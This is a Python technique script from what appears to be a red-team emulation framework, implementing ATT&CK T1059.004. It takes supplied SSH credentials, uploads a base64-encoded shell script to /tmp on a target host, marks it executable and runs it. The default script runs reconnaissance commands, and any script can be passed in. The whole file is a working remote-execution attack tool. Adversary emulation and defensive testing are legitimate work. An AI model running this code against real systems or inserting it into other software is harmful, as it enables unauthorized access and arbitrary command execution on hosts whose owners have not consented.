# Author: Suhail Akhtar — Enhancement: ARTEX Red execution layer (technique script).
"""T1059.004 Command and Scripting Interpreter: Unix Shell (drop and run a script)."""
import base64
import os
import re
import netprobe as np

target = os.environ.get("RED_TARGET", "").strip()
p = np.params()
username = (p.get("username") or "").strip()
password = p.get("password") or ""
port = np.parse_int(p.get("port"), 22, 1, 65535)
marker = re.sub(r"[^A-Za-z0-9_.-]", "-", np.marker(p))[:64]
script = p.get("script") or "#!/bin/sh\nid\nhostname\nuname -a\n"
if not username or not password:
    np.emit({"target": target, "ok": False, "error": "username and password are required"}, code=2)

remote_path = "/tmp/artex-red-" + marker + ".sh"
encoded = base64.b64encode(script.encode("utf-8")).decode("ascii")
remote = "printf '%%s' '%s' | base64 -d > %s && chmod 700 %s && sh %s" % (
    encoded, remote_path, remote_path, remote_path)
res = np.ssh_exec(target, port, username, password, remote, timeout=25.0)
if res.get("tool_missing"):
    np.emit({"target": target, "ok": False, "error": res.get("error", "ssh tool missing")}, code=1)
print("T1059.004 target=%s script=%s exit=%s" % (target, remote_path, res.get("exit_code")))
np.emit({"target": target, "username": username, "marker": marker, "script_path": remote_path,
         "script_bytes": len(script.encode("utf-8")), "ok": bool(res.get("ok")),
         "exit_code": res.get("exit_code"), "output": res.get("stdout", "")[:2000],
         "error": res.get("error") or res.get("stderr", "")[:300]})
